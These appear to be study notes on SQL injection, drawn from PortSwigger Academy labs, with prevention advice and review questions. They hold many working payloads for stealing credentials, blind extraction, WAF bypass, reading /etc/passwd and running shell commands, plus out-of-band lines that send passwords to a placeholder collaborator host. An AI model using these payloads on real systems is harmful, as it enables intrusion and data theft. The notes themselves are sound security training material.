# SQL injection (SQLi)

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *SQL injection*

Placeholders: `TARGET` is the vulnerable site and `COLLABORATOR` is your Burp Collaborator domain. In URLs and cookies, encode payloads: space as `+` or `%20`, `;` as `%3B`, `%` as `%25`, `#` as `%23`.

## Description

User input is concatenated into a SQL query, so an attacker can change the query itself. That allows reading other users' data, changing or deleting it, bypassing application logic and, on some configurations, compromising the server.

**Where the input can land:** the `WHERE` clause of a `SELECT` is the usual case, but it also happens in `UPDATE` values, `INSERT` values, table or column names, and `ORDER BY`.

**Variants**

| Variant | Signal available | Technique |
| --- | --- | --- |
| In-band | Query results in the page | Alter the condition, `UNION` |
| Error-based | Database error text | Make the error contain the data |
| Blind, boolean | Page differs when rows are returned | Conditional responses |
| Blind, conditional error | Page differs when the query fails | `CASE` plus a forced error |
| Blind, time-based | Response time only | Conditional delay |
| Blind, out-of-band | None, the query may run asynchronously | DNS lookup carrying data |
| Second-order | Input stored safely, used unsafely later | Inject in one request, observe in another |

## How to detect it

Test every input: URL and body parameters, cookies, headers, and values inside JSON or XML.

1. Send `'` and look for an error or anomaly. Then send `''`: if the anomaly disappears, the quote is reaching the query.
2. Send an expression that evaluates to the original value and one that does not. For a number, `5` against `6-1` and `6-2`.
3. Compare a true and a false condition: `' AND '1'='1` and `' AND '1'='2`.
4. Trigger a time delay.
5. Trigger an out-of-band interaction.

**Be careful with `OR 1=1`.** The same value may also reach an `UPDATE` or `DELETE`. Prefer `AND` conditions on real targets.

**Identify the database**

| Database | Version | Comment | Concatenation | Substring |
| --- | --- | --- | --- | --- |
| Oracle | `SELECT banner FROM v$version` | `--` or `/* */` | `'a'\|\|'b'` | `SUBSTR(s,1,1)` |
| Microsoft | `SELECT @@version` | `--` or `/* */` | `'a'+'b'` | `SUBSTRING(s,1,1)` |
| PostgreSQL | `SELECT version()` | `--` or `/* */` | `'a'\|\|'b'` | `SUBSTRING(s,1,1)` |
| MySQL | `SELECT @@version` | `#`, `/* */` or `-- ` with a trailing space | `CONCAT('a','b')` | `SUBSTRING(s,1,1)` |

## How to fix or prevent it

1. **Use parameterized queries** with a query string that is a hard-coded constant. Do not decide case by case which data is "trusted".
2. Table names, column names and `ORDER BY` cannot be parameters: **map the input to an allowlist**.
3. Treat data read back from the database as untrusted too. This is what stops second-order SQLi.
4. Run the application with a **least-privilege** database account: no `FILE`, no superuser, no `xp_cmdshell`. It limits the impact but does not fix the flaw.

Vulnerable:

```java
String query = "SELECT * FROM products WHERE category = '" + input + "'";
ResultSet rs = connection.createStatement().executeQuery(query);
```

Fixed:

```java
PreparedStatement st = connection.prepareStatement("SELECT * FROM products WHERE category = ?");
st.setString(1, input);
ResultSet rs = st.executeQuery();
```

## Techniques and payloads

### 1. Reveal hidden rows

**When:** a filter adds a hidden restriction, such as `AND released = 1`.

**Identify:** the page shows more items once the rest of the query is commented out.

```text
/filter?category=Gifts'--
/filter?category=Gifts'+OR+1=1--
```

Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data (Apprentice)

### 2. Bypass a login

**When:** the login query checks username and password together.

**Identify:** a quote in the username changes the response.

```text
username=administrator'--&password=x
```

Lab: SQL injection vulnerability allowing login bypass (Apprentice)

### 3. Prepare a UNION attack

**When:** query results appear in the page. The injected query needs the same number of columns and compatible types.

**Count columns.** Increase until the response changes:

```text
' ORDER BY 1--
' ORDER BY 2--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
```

With `ORDER BY`, the first error means you went one too far. With `UNION`, the error disappears when the count is right. `NULL` works because it converts to any common type.

**Find a text column.** Move the string along:

```text
' UNION SELECT 'abc',NULL,NULL--
' UNION SELECT NULL,'abc',NULL--
```

**Oracle** requires a `FROM` clause (optional only from version 23ai):

```text
' UNION SELECT NULL,NULL FROM dual--
```

Labs:

- SQL injection UNION attack, determining the number of columns returned by the query (Practitioner)
- SQL injection UNION attack, finding a column containing text (Practitioner)

### 4. Extract data with UNION

**When:** you know the column count and have at least one text column.

```text
' UNION SELECT username,password FROM users--
```

With only one text column, join the values with a separator:

```text
' UNION SELECT NULL,username||'~'||password FROM users--
```

Labs:

- SQL injection UNION attack, retrieving data from other tables (Practitioner)
- SQL injection UNION attack, retrieving multiple values in a single column (Practitioner)

### 5. Fingerprint the database and list its schema

**When:** you do not know the database type, or the table and column names.

**Identify:** the version query that works tells you the database.

```text
' UNION SELECT @@version,NULL#
' UNION SELECT banner,NULL FROM v$version--
```

Most databases:

```text
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
```

Oracle, where unquoted names are stored in upper case:

```text
' UNION SELECT table_name,NULL FROM all_tables--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--
```

Labs:

- SQL injection attack, querying the database type and version on Oracle (Practitioner)
- SQL injection attack, querying the database type and version on MySQL and Microsoft (Practitioner)
- SQL injection attack, listing the database contents on non-Oracle databases (Practitioner)
- SQL injection attack, listing the database contents on Oracle (Practitioner)

### 6. Blind: conditional responses

**When:** the page changes depending on whether the query returns rows.

**Identify:** a message is present with the first payload and missing with the second.

```text
Cookie: visitorId=xyz' AND '1'='1
Cookie: visitorId=xyz' AND '1'='2
```

Ask yes/no questions: does the table exist, how long is the value, what is each character?

```text
xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>10)='a
xyz' AND (SELECT SUBSTRING(password,§1§,1) FROM users WHERE username='administrator')='§a§
```

In Intruder, use Cluster bomb (position and character) and Grep - Match on the message. Comparing with `>` and halving the range needs far fewer requests.

Lab: Blind SQL injection with conditional responses (Practitioner)

### 7. Blind: conditional errors

**When:** returning rows or not makes no difference, but a SQL error does.

**Identify:** `'` gives an error and `''` does not. Confirm it is SQL with a valid and an invalid subquery:

```text
xyz'||(SELECT '' FROM dual)||'
xyz'||(SELECT '' FROM not_a_table)||'
```

Force an error only when the condition is true (Oracle):

```text
xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
xyz'||(SELECT CASE WHEN SUBSTR(password,§1§,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

The subquery must return a single row. On Oracle, add `WHERE ROWNUM = 1` when needed.

Other databases:

```text
Microsoft:   SELECT CASE WHEN (COND) THEN 1/0 ELSE NULL END
PostgreSQL:  1=(SELECT CASE WHEN (COND) THEN 1/(SELECT 0) ELSE NULL END)
MySQL:       SELECT IF(COND,(SELECT table_name FROM information_schema.tables),'a')
```

Lab: Blind SQL injection with conditional errors (Practitioner)

### 8. Make the error message show the data

**When:** the application displays raw database errors.

**Identify:** `'` returns an error that includes part of the query.

Cast text to a number so the error quotes the value (PostgreSQL):

```text
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

If the query is cut by a length limit, delete the original value to save characters. `LIMIT 1` avoids the "more than one row" error.

Other databases:

```text
Microsoft:  SELECT 'foo' WHERE 1=(SELECT 'secret')
MySQL:      AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT 'secret')))
```

Lab: Visible error-based SQL injection (Practitioner)

### 9. Blind: time delays

**When:** errors are handled and the page never changes, but the query runs synchronously.

**Identify:** a consistent delay that scales with the number you send.

```text
PostgreSQL:  x'||pg_sleep(10)--
Microsoft:   '; WAITFOR DELAY '0:0:10'--
MySQL:       ' AND SLEEP(10)#
Oracle:      '||dbms_pipe.receive_message(('a'),10)||'
```

In MySQL, `AND` runs the delay only if a row matches the condition before it, and once per matching row. In Oracle, the database user needs permission to execute `DBMS_PIPE`.

Conditional delay (PostgreSQL, stacked query):

```text
x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,§1§,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

In Intruder, use a resource pool with one concurrent request and sort by "Response received".

Labs:

- Blind SQL injection with time delays (Practitioner)
- Blind SQL injection with time delays and information retrieval (Practitioner)

### 10. Blind: out-of-band

**When:** the query runs in another thread, so nothing in the response helps.

**Identify:** a DNS lookup arrives in Collaborator. DNS is often allowed out even when HTTP is not.

```text
Microsoft:   '; exec master..xp_dirtree '//COLLABORATOR/a'--
PostgreSQL:  '; copy (SELECT '') to program 'nslookup COLLABORATOR'--
MySQL:       LOAD_FILE('\\\\COLLABORATOR\\a')        (Windows only)
```

These need privileges: `COPY ... TO PROGRAM` requires a superuser or the `pg_execute_server_program` role, and `LOAD_FILE` requires `FILE` and a permissive `secure_file_priv`.

Oracle, through an XXE in an unpatched XML parser, with the data placed in the subdomain:

```text
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.COLLABORATOR/"> %remote;]>'),'/l') FROM dual--
```

To test only the interaction, remove the inner `SELECT`. URL-encode the whole payload, because it contains `%`, `;`, `=` and `?`.

Labs:

- Blind SQL injection with out-of-band interaction (Practitioner)
- Blind SQL injection with out-of-band data exfiltration (Practitioner)

### 11. Bypass a WAF with the input format

**When:** the parameter travels in XML or JSON, and keywords such as `UNION` are blocked.

**Identify:** an arithmetic expression is evaluated (`<branchId>1+1</branchId>`), but SQL keywords return a block page.

The WAF reads the raw body, while the application decodes it first. Encode characters as XML entities:

```xml
<branchId>1 &#x55;NION &#x53;ELECT username||'~'||password FROM users</branchId>
```

The Hackvertor extension does this with `<@hex_entities>...</@hex_entities>`.

Lab: SQL injection with filter bypass via XML encoding (Practitioner)

Other keyword filter bypasses from the cheat sheet:

```text
SeLeCT
SELECT/**/username/**/FROM/**/users
/*!SELECT*/          (MySQL only)
```

## Beyond the Academy

Additions that do not come from the Academy.

### Injection in ORDER BY

`UNION` does not work after `ORDER BY`, and the value is not inside quotes. Use a conditional expression and watch how the order changes:

```text
sort=(CASE WHEN (1=1) THEN price ELSE id END)
sort=(CASE WHEN (1=2) THEN price ELSE id END)
```

Both branches must have compatible types. Mixing a text and a numeric column fails on PostgreSQL and SQL Server.

### Finding second-order SQLi

Register or save values containing a quote, such as `test'`, then visit every feature that uses them later: profile, password change, exports, admin search. The error appears there, not where you saved the value.

### Confirm quickly with sqlmap

Save the request from Burp and mark the injection point with `*`:

```bash
sqlmap -r request.txt --batch --level 3 --risk 1
sqlmap -r request.txt -p id --dbms postgresql --technique T --time-sec 5
sqlmap -r request.txt --second-url "https://TARGET/profile"
```

Keep `--risk 1` on production: risk 2 adds heavy time-based queries, and risk 3 adds `OR` conditions that can modify many rows in an `UPDATE` or `DELETE`.

### From SQLi to files or commands

This needs high database privileges, and explicit permission on a real engagement.

```text
MySQL:       ' UNION SELECT LOAD_FILE('/etc/passwd'),NULL#
PostgreSQL:  '; CREATE TABLE t(o text); COPY t FROM PROGRAM 'id'--
Microsoft:   '; EXEC xp_cmdshell 'whoami'--
```

`xp_cmdshell` is disabled by default and needs `sysadmin` to enable it. The PostgreSQL payload needs stacked queries, and leaves a table that you must drop afterwards.

### ORMs are not a guarantee

Look for raw query helpers in source code: `raw()`, `extra()`, `whereRaw()`, `Sequelize.literal()`, `$queryRawUnsafe`, or string interpolation inside HQL/JPQL.

### Avoiding false positives

- Repeat time-based tests with different delays (0, 5 and 10 seconds). A slow server does not scale with your number.
- A WAF that blocks `'` also produces a "different response".
- An error 500 alone may be a failed type conversion, not an injection. Confirm with `''` or a true/false pair.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why do prepared statements work, and what do they not cover?</summary>

The structure of the query is fixed before the values arrive, so a value is never read as SQL. They do not cover table names, column names or `ASC` and `DESC`, which cannot be parameters, and they do not help if text is still concatenated into the statement. Those parts need an allowlist.

</details>

<details>
<summary>How can an injection in <code>ORDER BY</code> be exploited if <code>UNION</code> is not possible there?</summary>

The position accepts an expression. A `CASE` that sorts by one column or another according to a condition gives a boolean channel through the order of the rows. An error or a delay inside the expression can also work, depending on the database.

</details>

<details>
<summary>Why is second-order SQL injection hard to detect?</summary>

The input is stored safely, and the fault appears later, when another function reads the value and concatenates it into a query. The request that injects and the one that fails are different, so a scanner that looks only at the immediate response misses it. Data from the database must be treated as untrusted too.

</details>

<details>
<summary>Why is <code>OR 1=1</code> a poor test on a real system?</summary>

The same value may reach an `UPDATE` or `DELETE`, where a condition that is always true affects every row. It can also return a huge result. A pair such as `AND 1=1` and `AND 1=2` proves the same without widening the selection.

</details>

## References

- [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
